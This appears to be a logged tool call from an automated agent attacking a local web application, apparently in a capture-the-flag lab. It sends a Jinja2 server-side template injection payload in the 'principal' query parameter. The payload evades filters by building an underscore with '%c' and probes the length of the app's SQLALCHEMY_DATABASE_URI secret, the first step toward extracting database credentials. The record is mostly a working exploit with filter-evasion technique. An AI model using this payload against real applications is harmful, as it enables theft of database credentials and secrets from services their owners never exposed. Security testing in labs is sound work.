# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 确定URI值长度：逐字符迭代输出49拼接

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; output '49' repeated N times means value length is N; single '49' means length 1; '494949' means length 3","directly_call_identifier":"uri_value_length_count","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"loan_principal","method":"GET","query-params":"principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%for c in val%}{%print(7*7)%}{%endfor%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"},"human_readable_thought":"确定URI值长度：逐字符迭代输出49拼接"}
```

